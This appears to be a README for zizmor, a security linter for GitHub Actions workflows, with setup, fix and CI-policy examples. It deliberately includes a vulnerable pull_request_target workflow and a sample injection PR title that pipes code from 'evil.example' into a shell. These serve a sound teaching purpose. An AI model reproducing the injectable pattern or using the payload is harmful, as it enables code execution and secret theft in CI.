# zizmor

**zizmor is a static analyzer for GitHub Actions: it finds security flaws in your workflows and composite actions, such as script injection, over-broad tokens and unpinned dependencies, before an attacker can use them to reach your secrets or releases.**

CI is often the most privileged and least reviewed code a team owns. A workflow can hold cloud credentials, publish packages and push to `main`, yet its YAML rarely gets the scrutiny application code does. Two well-known attack patterns show the risk:

- **Injection:** untrusted text, such as a pull request title, is expanded into a shell script and runs as code.
- **Mutable dependencies:** a third-party action's tag is moved to malicious code. This happened to `tj-actions/changed-files` in March 2025, exposing secrets in the build logs of affected repositories.

## Primary use cases and when to adopt it

- **Gate workflow changes in CI:** lint every pull request that touches `.github/`, as you would application code.
- **Audit existing repositories:** scan a local checkout, or a remote repository by its `owner/repo` slug, without running any workflows.
- **Enforce supply-chain policy:** require third-party actions to be pinned to a commit SHA, with looser rules for owners you trust.
- **Reduce token exposure:** find jobs using default `GITHUB_TOKEN` permissions and checkouts that leave credentials on disk.
- **Check related config:** it also reads Dependabot and pre-commit configuration.

**Adopt it when** you use GitHub Actions and your workflows publish artifacts, deploy or accept outside contributions. It is a single binary that needs no server, so the main cost is triaging the first run.

**How it compares:** `actionlint` checks that a workflow is *correct* (syntax, expression types, shell errors), while zizmor checks that it is *safe*, so many teams run both. Semgrep covers application code broadly, and Gitleaks finds secrets already committed. If you use GitLab CI, Jenkins or another CI system, zizmor does not apply.

## Getting started

These examples were checked against zizmor 1.33.1. The CI workflow in example 3 was not run on GitHub.

### 1. Scan a vulnerable workflow

```bash
uvx zizmor --version        # run without installing
pip install zizmor          # or: brew install zizmor
```

Save this as `.github/workflows/pr.yml`. It is deliberately unsafe:

```yaml
name: PR greeter
on: pull_request_target
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "Checking ${{ github.event.pull_request.title }}"
```

```bash
zizmor --offline .
```

It reports five findings (output abridged):

```text
warning[artipacked]: credential persistence through GitHub Actions artifacts
warning[excessive-permissions]: overly broad permissions
error[dangerous-triggers]: use of fundamentally insecure workflow trigger
error[template-injection]: code injection via template expansion
error[unpinned-uses]: unpinned action reference
```

The most direct hole is `template-injection`. GitHub substitutes `${{ ... }}` into the script *before* the shell starts, so a PR titled `"; curl evil.example | sh; "` becomes part of the program. `pull_request_target` makes it worse, because the job runs in the base repository's context, with access to its secrets, even for PRs from forks.

### 2. Fix the findings

This version passes cleanly:

```yaml
name: PR greeter
on: pull_request
permissions: {}
jobs:
  greet:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - run: echo "Checking $PR_TITLE"
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
```

The key change is passing the title through an environment variable. The shell then treats it as data, not source code.

zizmor can make some of these edits for you:

```bash
zizmor --fix .        # safe fixes only
zizmor --fix=all .    # also fixes that may change behavior; review the diff
```

On the file above, `--fix=all` offline repaired the injection and the checkout credentials. The trigger, permissions and pinning were left to do by hand.

### 3. Enforce it in CI, with a policy

```yaml
# .github/workflows/zizmor.yml
name: Workflow security
on:
  push:
    branches: [main]
  pull_request:

permissions: {}

jobs:
  zizmor:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      actions: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: zizmorcore/zizmor-action@1b4550e929643b8b26a62303c6bd64814271a4f1 # v0.9.2
        with:
          advanced-security: false   # fail the job on findings
```

Tune the rules in `.github/zizmor.yml`:

```yaml
rules:
  unpinned-uses:
    config:
      policies:
        "actions/*": ref-pin   # tags are acceptable for GitHub's own actions
        "*": hash-pin          # everything else needs a commit SHA
  dangerous-triggers:
    ignore:
      - pr.yml                 # reviewed exception
```

For a one-off exception, use an inline comment with a reason:

```yaml
on: pull_request_target # zizmor: ignore[dangerous-triggers] labels only, no checkout
```

## Common pitfalls and things to watch out for

- **A green check may not mean "no findings."** SARIF output always exits 0 when the audit completes, even with findings. The official action uses this mode by default, sending results to GitHub code scanning. To block merges, either set `advanced-security: false` or add a code scanning rule to your branch ruleset. In other formats, exit codes 11 to 14 indicate the highest severity found.
- **Offline runs check less.** Without a GitHub token, the CLI defaults to offline mode and skips audits such as `known-vulnerable-actions` and `impostor-commit`. This is a common reason for CI reporting findings that a laptop does not. For a full local run, use `GH_TOKEN=$(gh auth token) zizmor .`.
- **SHA pins go stale.** A pinned action stops receiving security fixes too. Pair pinning with Renovate or Dependabot, and keep the `# v7.0.1` comment so people and bots can tell which version it is.
- **Pinning is not vetting.** A SHA guarantees the code won't change, not that it is safe. A pinned action can also download unpinned tools at runtime.
- **Quoting does not fix injection.** `"${{ github.event.issue.title }}"` is still vulnerable, because the value can contain its own closing quote. Use an environment variable, and quote that.
- **Swapping `pull_request_target` for `pull_request` can break things.** Fork PRs then get a read-only token and no secrets. If you need to comment on or label fork PRs, keep the privileged job separate and never let it check out or run the PR's code.
- **Ignore comments must be real YAML comments.** Inside a `run: |` block, the comment is just script text and has no effect. Put it on the `run: |` line instead.
- **Start with the default persona.** `--persona=pedantic` and `--persona=auditor` are deliberately noisier. In an older repository, begin with `--min-severity=high`, clear those findings, then lower the threshold.
- **It only sees the YAML.** Scripts your workflows call, repository settings, branch protection and cloud-side OIDC trust policies all need their own review.

## Further reading

- Documentation: https://docs.zizmor.sh
- Audit rules, with remediation advice: https://docs.zizmor.sh/audits/
- GitHub Action: https://github.com/zizmorcore/zizmor-action
